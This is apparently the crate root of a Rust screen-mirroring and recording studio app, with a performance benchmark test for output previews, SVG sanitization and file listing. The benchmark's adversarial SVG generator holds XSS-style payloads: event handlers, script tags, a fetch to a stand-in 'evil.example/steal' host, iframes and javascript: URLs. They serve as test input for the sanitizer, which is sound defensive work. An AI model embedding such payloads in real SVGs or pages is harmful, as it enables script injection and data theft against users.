#![cfg_attr(not(test), deny(clippy::unwrap_used, clippy::expect_used))]

pub mod app_updater;
pub mod binary_finder;
pub mod color_grade;
pub mod command_builder;
pub mod error;
pub mod models;
pub mod obs_ws;
pub mod parsers;
pub mod photo_stream;
pub mod platform;
pub mod process_controller;
pub mod scrcpy_downloader;
pub mod storage;
pub mod studio_logic;
pub mod svg_sanitize;
#[cfg(feature = "tauri-app")]
pub mod tauri_app;
pub mod window_mirror;
pub mod wireless_adb;

#[cfg(test)]
mod perf_benchmarks {
    use crate::models::StudioSettings;
    use crate::storage;
    use crate::studio_logic::compute_output_preview;
    use crate::svg_sanitize::sanitize_svg_bytes;
    use std::fs;
    use std::hint::black_box;
    use std::path::PathBuf;
    use std::time::{Instant, SystemTime, UNIX_EPOCH};

    fn make_clean_svg(target_bytes: usize) -> Vec<u8> {
        let mut s = String::with_capacity(target_bytes + 512);
        s.push_str(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1024 1024"><defs><linearGradient id="bg" x1="0" y1="0" x2="1" y2="1"><stop offset="0%" stop-color="#0ea5e9"/><stop offset="100%" stop-color="#6366f1"/></linearGradient><g id="dot"><circle cx="12" cy="12" r="8" fill="#ffffff"/></g></defs><rect width="1024" height="1024" rx="128" fill="url(#bg)"/>"##,
        );
        let mut idx = 0usize;
        while s.len() + 120 < target_bytes {
            let x = (idx * 37) % 900;
            let y = (idx * 53) % 900;
            s.push_str(&format!(
                r##"<path id="p{idx}" d="M{x} {y} C{} {} {} {} {} {} Z" fill="url(#bg)" stroke="#e2e8f0" stroke-width="2" opacity="0.85"/>"##,
                x + 20,
                y + 10,
                x + 40,
                y + 30,
                x + 60,
                y + 15
            ));
            if idx.is_multiple_of(10) {
                s.push_str(&format!(
                    r##"<use href="#dot" x="{x}" y="{y}"/><text x="{x}" y="{y}" font-size="14">Layer {idx}</text>"##
                ));
            }
            idx += 1;
        }
        s.push_str("</svg>");
        s.into_bytes()
    }

    fn make_adversarial_svg(target_bytes: usize) -> Vec<u8> {
        let mut s = String::with_capacity(target_bytes + 1024);
        s.push_str(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512" onload="alert(1)"><script>fetch('https://evil.example/steal')</script><ScRiPt type="text/javascript">alert(2)</ScRiPt><foreignObject width="100" height="100"><div onclick="pwn()">hi</div></foreignObject><iframe src="https://evil.example/frame"></iframe><embed src="https://evil.example/a.swf"/><object data="https://evil.example/o"></object><image href="https://evil.example/a.png"/><image xlink:href="data:image/png;base64,AA=="/><use href="https://evil.example/s.svg#x"/><use href="#local"/><a href="javascript:alert(3)"><rect fill="url(https://evil.example/p)" width="10" height="10" onmouseover="x()"/></a><animate attributeName="href" to="javascript:alert(4)"/>"##,
        );
        let mut idx = 0usize;
        while s.len() + 140 < target_bytes {
            let x = (idx * 29) % 480;
            let y = (idx * 41) % 480;
            if idx.is_multiple_of(5) {
                s.push_str(&format!(
                    r##"<g onclick="evil({idx})"><rect x="{x}" y="{y}" width="32" height="32" style="fill:url(https://evil.example/{idx})"/></g>"##
                ));
            } else {
                s.push_str(&format!(
                    r##"<path d="M{x} {y} L{} {} L{} {} Z" fill="#38bdf8" opacity="0.7"/>"##,
                    x + 16,
                    y + 24,
                    x + 32,
                    y + 8
                ));
            }
            idx += 1;
        }
        s.push_str("</svg>");
        s.into_bytes()
    }

    fn unique_bench_dir(label: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        std::env::temp_dir().join(format!(
            "scrcpy_studio_bench_{label}_{}_{nanos}",
            std::process::id()
        ))
    }

    fn make_sample_png_bytes(w: u32, h: u32) -> Vec<u8> {
        let mut buf = Vec::new();
        {
            let mut enc = png::Encoder::new(&mut buf, w, h);
            enc.set_color(png::ColorType::Rgba);
            enc.set_depth(png::BitDepth::Eight);
            let mut writer = enc.write_header().expect("png header");
            let pixels = vec![128u8; (w as usize) * (h as usize) * 4];
            writer.write_image_data(&pixels).expect("png data");
        }
        buf
    }

    #[test]
    #[ignore = "Release performance benchmark; run with cargo test --release --no-default-features bench_command_svg_storage -- --ignored --nocapture"]
    fn bench_command_svg_storage() {
        // 1. compute_output_preview (2,000 iterations)
        let settings = StudioSettings {
            record_filename_template: "{date}_{time}_{preset}_{codec}_{fps}".to_string(),
            preset_slug: "YouTube 4K Studio".to_string(),
            camera_size: "1920x1080".to_string(),
            camera_fps: 60,
            record_format: "mkv".to_string(),
            ..StudioSettings::default()
        };
        for _ in 0..10 {
            black_box(compute_output_preview(r"C:\Videos\Studio", &settings));
        }
        let preview_iters = 2_000usize;
        let t0 = Instant::now();
        for _ in 0..preview_iters {
            black_box(compute_output_preview(r"C:\Videos\Studio", &settings));
        }
        let preview_elapsed = t0.elapsed();

        // 2. sanitize_svg_bytes (clean ~8 KB, clean ~50 KB, adversarial ~8 KB)
        let clean_8k = make_clean_svg(8 * 1024);
        let clean_50k = make_clean_svg(50 * 1024);
        let adv_8k = make_adversarial_svg(8 * 1024);

        // Warm up OnceLock regexes
        let _ = black_box(sanitize_svg_bytes(&clean_8k).expect("clean 8k"));
        let _ = black_box(sanitize_svg_bytes(&adv_8k).expect("adv 8k"));

        let svg_8k_iters = 200usize;
        let t1 = Instant::now();
        for _ in 0..svg_8k_iters {
            black_box(sanitize_svg_bytes(&clean_8k).expect("clean 8k"));
        }
        let svg_clean_8k_elapsed = t1.elapsed();

        let svg_50k_iters = 100usize;
        let t2 = Instant::now();
        for _ in 0..svg_50k_iters {
            black_box(sanitize_svg_bytes(&clean_50k).expect("clean 50k"));
        }
        let svg_clean_50k_elapsed = t2.elapsed();

        let svg_adv_iters = 200usize;
        let t3 = Instant::now();
        for _ in 0..svg_adv_iters {
            black_box(sanitize_svg_bytes(&adv_8k).expect("adv 8k"));
        }
        let svg_adv_8k_elapsed = t3.elapsed();

        // 3. storage::list_photos (300 PNG files: cold scan + warm repeated scan)
        let photo_dir = unique_bench_dir("photos_300");
        fs::create_dir_all(&photo_dir).expect("create photo_dir");
        let png_bytes = make_sample_png_bytes(64, 36);
        for i in 0..300usize {
            let path = photo_dir.join(format!("Photo_20261230_{i:04}.png"));
            fs::write(&path, &png_bytes).expect("write png");
        }
        for i in 0..20usize {
            fs::write(photo_dir.join(format!("notes_{i:02}.txt")), b"ignore").expect("write txt");
        }

        let t_photo_cold = Instant::now();
        let cold_photos = black_box(storage::list_photos(&photo_dir));
        let photo_cold_elapsed = t_photo_cold.elapsed();
        assert_eq!(cold_photos.len(), 300);
        assert_eq!(cold_photos[0].width, 64);
        assert_eq!(cold_photos[0].height, 36);

        let photo_warm_iters = 50usize;
        let t_photo_warm = Instant::now();
        for _ in 0..photo_warm_iters {
            let res = black_box(storage::list_photos(&photo_dir));
            assert_eq!(res.len(), 300);
        }
        let photo_warm_elapsed = t_photo_warm.elapsed();
        let _ = fs::remove_dir_all(&photo_dir);

        // 4. storage::list_recordings (300 recording files: .mkv / .mp4)
        let rec_dir = unique_bench_dir("recs_300");
        fs::create_dir_all(&rec_dir).expect("create rec_dir");
        for i in 0..300usize {
            let ext = if i % 2 == 0 { "mkv" } else { "mp4" };
            let path = rec_dir.join(format!("YT_2026-12-30_{i:04}.{ext}"));
            fs::write(&path, b"dummy-recording-header-bytes").expect("write rec");
        }
        for i in 0..20usize {
            fs::write(rec_dir.join(format!("sidecar_{i:02}.json")), b"{}").expect("write json");
        }
        let rec_dir_str = rec_dir.to_string_lossy().into_owned();
        let rec_iters = 50usize;
        let t_rec = Instant::now();
        for _ in 0..rec_iters {
            let res = black_box(storage::list_recordings(&rec_dir_str));
            assert_eq!(res.len(), 300);
        }
        let rec_elapsed = t_rec.elapsed();
        let _ = fs::remove_dir_all(&rec_dir);

        println!("=== BENCHMARK RESULTS ===");
        println!(
            "compute_output_preview ({preview_iters} iters): total={:.3} ms, per_call={:.3} us",
            preview_elapsed.as_secs_f64() * 1e3,
            preview_elapsed.as_secs_f64() * 1e6 / (preview_iters as f64)
        );
        println!(
            "sanitize_svg_bytes clean ~8KB ({} B, {svg_8k_iters} iters): total={:.3} ms, per_call={:.3} us",
            clean_8k.len(),
            svg_clean_8k_elapsed.as_secs_f64() * 1e3,
            svg_clean_8k_elapsed.as_secs_f64() * 1e6 / (svg_8k_iters as f64)
        );
        println!(
            "sanitize_svg_bytes clean ~50KB ({} B, {svg_50k_iters} iters): total={:.3} ms, per_call={:.3} us",
            clean_50k.len(),
            svg_clean_50k_elapsed.as_secs_f64() * 1e3,
            svg_clean_50k_elapsed.as_secs_f64() * 1e6 / (svg_50k_iters as f64)
        );
        println!(
            "sanitize_svg_bytes adversarial ~8KB ({} B, {svg_adv_iters} iters): total={:.3} ms, per_call={:.3} us",
            adv_8k.len(),
            svg_adv_8k_elapsed.as_secs_f64() * 1e3,
            svg_adv_8k_elapsed.as_secs_f64() * 1e6 / (svg_adv_iters as f64)
        );
        println!(
            "storage::list_photos 300 PNGs (cold, 1 iter): total={:.3} ms",
            photo_cold_elapsed.as_secs_f64() * 1e3
        );
        println!(
            "storage::list_photos 300 PNGs (warm, {photo_warm_iters} iters): total={:.3} ms, per_call={:.3} ms",
            photo_warm_elapsed.as_secs_f64() * 1e3,
            photo_warm_elapsed.as_secs_f64() * 1e3 / (photo_warm_iters as f64)
        );
        println!(
            "storage::list_recordings 300 files ({rec_iters} iters): total={:.3} ms, per_call={:.3} ms",
            rec_elapsed.as_secs_f64() * 1e3,
            rec_elapsed.as_secs_f64() * 1e3 / (rec_iters as f64)
        );
    }
}
